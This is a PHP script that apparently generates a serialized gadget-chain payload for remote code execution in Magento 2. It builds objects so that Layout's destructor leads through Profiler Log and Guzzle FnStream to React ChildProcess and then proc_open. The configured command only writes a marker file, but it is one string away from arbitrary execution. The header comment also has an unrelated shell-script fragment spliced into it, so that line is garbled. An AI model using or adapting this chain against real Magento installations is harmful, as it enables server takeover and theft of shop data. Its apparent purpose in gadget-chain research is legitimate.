<?php
/**
 * PHP deserialization-chain payload generator
 * project: magento2  chain: rce-layout-log-fnstream
 * chain: RCE-04: Layout::__destruct() -> Log::__destruct() -> echo -> FnStream::__toString() -> proc_open() set -u ROOT=$(cd "$(dirname "$0")/../.." && pwd); cd "$ROOT" \|\| exit 1 PHP=${EXH_PHP:-/data/phpggc-hunt/bin/php}; H=/data
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-layout-log-fnstream.php > payload.ser
 */

namespace Magento\Framework\View {
#[\AllowDynamicProperties]
class Layout {
    public $_xml;
    public $_elementClass;
    public $_xpathExtends;
    public $_update;
    public $_blocks;
    public $_output;
    public $sharedBlocks;
    public $_renderingOutput;
    public $_renderElementCache;
    public $structure;
    public $_renderers;
    public $_eventManager;
    public $_processorFactory;
    public $messageManager;
    public $isPrivate;
    public $themeResolver;
    public $readerPool;
    public $cacheable;
    public $generatorPool;
    public $builder;
    public $cache;
    public $readerContextFactory;
    public $generatorContextFactory;
    public $readerContext;
    public $appState;
    public $logger;
    public $serializer;
    public $cacheLifetime;
    public $isCacheableCache;
}
}

namespace Magento\Framework\ObjectManager\Profiler {
#[\AllowDynamicProperties]
class Log {
    public $currentItem;
    public $data;
    public $roots;
    public $used;
    public $stats;
}
}

namespace Magento\Framework\ObjectManager\Profiler\Tree {
#[\AllowDynamicProperties]
class Item {
    public $class;
    public $parent;
    public $hash;
    public $children;
}
}

namespace GuzzleHttp\Stream {
#[\AllowDynamicProperties]
class FnStream {
    public $methods;
    public $_fn___toString;
}
}

namespace React\ChildProcess {
#[\AllowDynamicProperties]
class Process {
    public $listeners;
    public $onceListeners;
    public $stdin;
    public $stdout;
    public $stderr;
    public $pipes;
    public $cmd;
    public $cwd;
    public $env;
    public $fds;
    public $enhanceSigchildCompatibility;
    public $sigchildPipe;
    public $process;
    public $status;
    public $exitCode;
    public $fallbackExitCode;
    public $stopSignal;
    public $termSignal;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Magento\\Framework\\View\\Layout'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00_xml", "\x00*\x00_elementClass", "\x00*\x00_xpathExtends", "\x00*\x00_update", "\x00*\x00_blocks", "\x00*\x00_output", "\x00*\x00sharedBlocks", "\x00*\x00_renderingOutput", "\x00*\x00_renderElementCache", "\x00*\x00structure", "\x00*\x00_renderers", "\x00*\x00_eventManager", "\x00*\x00_processorFactory", "\x00*\x00messageManager", "\x00*\x00isPrivate", "\x00*\x00themeResolver", "\x00*\x00readerPool", "\x00*\x00cacheable", "\x00*\x00generatorPool", "\x00*\x00builder", "\x00*\x00cache", "\x00*\x00readerContextFactory", "\x00*\x00generatorContextFactory", "\x00*\x00readerContext", "\x00*\x00appState", "\x00*\x00logger", "\x00Magento\\Framework\\View\\Layout\x00serializer", "\x00Magento\\Framework\\View\\Layout\x00cacheLifetime", "\x00Magento\\Framework\\View\\Layout\x00isCacheableCache"];
setp($v1, "_xml", null);
setp($v1, "_elementClass", "Magento\\Framework\\Simplexml\\Element");
setp($v1, "_xpathExtends", "//*[@extends]");
$v5 = (new \ReflectionClass('Magento\\Framework\\ObjectManager\\Profiler\\Log'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00*\x00currentItem", "\x00*\x00data", "\x00*\x00roots", "\x00*\x00used", "\x00*\x00stats"];
setp($v5, "currentItem", null);
setp($v5, "data", []);
$v9 = (new \ReflectionClass('Magento\\Framework\\ObjectManager\\Profiler\\Tree\\Item'))->newInstanceWithoutConstructor();
$v9->__props = ["\x00*\x00class", "\x00*\x00parent", "\x00*\x00hash", "\x00*\x00children"];
$v10 = (new \ReflectionClass('GuzzleHttp\\Stream\\FnStream'))->newInstanceWithoutConstructor();
$v10->__props = ["\x00GuzzleHttp\\Stream\\FnStream\x00methods", "_fn___toString"];
$v12 = [];
$v13 = (new \ReflectionClass('React\\ChildProcess\\Process'))->newInstanceWithoutConstructor();
$v13->__props = ["\x00*\x00listeners", "\x00*\x00onceListeners", "stdin", "stdout", "stderr", "pipes", "\x00React\\ChildProcess\\Process\x00cmd", "\x00React\\ChildProcess\\Process\x00cwd", "\x00React\\ChildProcess\\Process\x00env", "\x00React\\ChildProcess\\Process\x00fds", "\x00React\\ChildProcess\\Process\x00enhanceSigchildCompatibility", "\x00React\\ChildProcess\\Process\x00sigchildPipe", "\x00React\\ChildProcess\\Process\x00process", "\x00React\\ChildProcess\\Process\x00status", "\x00React\\ChildProcess\\Process\x00exitCode", "\x00React\\ChildProcess\\Process\x00fallbackExitCode", "\x00React\\ChildProcess\\Process\x00stopSignal", "\x00React\\ChildProcess\\Process\x00termSignal"];
setp($v13, "listeners", []);
setp($v13, "onceListeners", []);
setp($v13, "stdin", null);
setp($v13, "stdout", null);
setp($v13, "stderr", null);
setp($v13, "pipes", []);
setp($v13, "cmd", "printf HUNT_RCE_magento2lay > /data/phpggc-hunt/projects/magento2/exh/work/rce-layout-log-fnstream.txt");
setp($v13, "cwd", null);
setp($v13, "env", null);
setp($v13, "fds", [0 => [0 => "pipe", 1 => "r"], 1 => [0 => "pipe", 1 => "w"], 2 => [0 => "pipe", 1 => "w"]]);
setp($v13, "enhanceSigchildCompatibility", false);
setp($v13, "sigchildPipe", null);
setp($v13, "process", null);
setp($v13, "status", null);
setp($v13, "exitCode", null);
setp($v13, "fallbackExitCode", null);
setp($v13, "stopSignal", null);
setp($v13, "termSignal", null);
$v12[0] = $v13;
$v12[1] = "start";
setp($v10, "methods", ["__toString" => $v12]);
$v42 = [];
$v42[0] = $v13;
$v42[1] = "start";
setp($v10, "_fn___toString", $v42);
setp($v9, "class", $v10);
setp($v9, "parent", null);
setp($v9, "hash", "exh");
setp($v9, "children", []);
setp($v5, "roots", [0 => $v9]);
setp($v5, "used", []);
setp($v5, "stats", ["total" => 1, "used" => 0, "unused" => 1]);
setp($v1, "_update", $v5);
setp($v1, "_blocks", []);
setp($v1, "_output", []);
setp($v1, "sharedBlocks", []);
setp($v1, "_renderingOutput", null);
setp($v1, "_renderElementCache", []);
setp($v1, "structure", null);
setp($v1, "_renderers", []);
setp($v1, "_eventManager", null);
setp($v1, "_processorFactory", null);
setp($v1, "messageManager", null);
setp($v1, "isPrivate", false);
setp($v1, "themeResolver", null);
setp($v1, "readerPool", null);
setp($v1, "cacheable", null);
setp($v1, "generatorPool", null);
setp($v1, "builder", null);
setp($v1, "cache", null);
setp($v1, "readerContextFactory", null);
setp($v1, "generatorContextFactory", null);
setp($v1, "readerContext", null);
setp($v1, "appState", null);
setp($v1, "logger", null);
setp($v1, "serializer", null);
setp($v1, "cacheLifetime", null);
setp($v1, "isCacheableCache", null);

echo hunt_ws($v1);
}
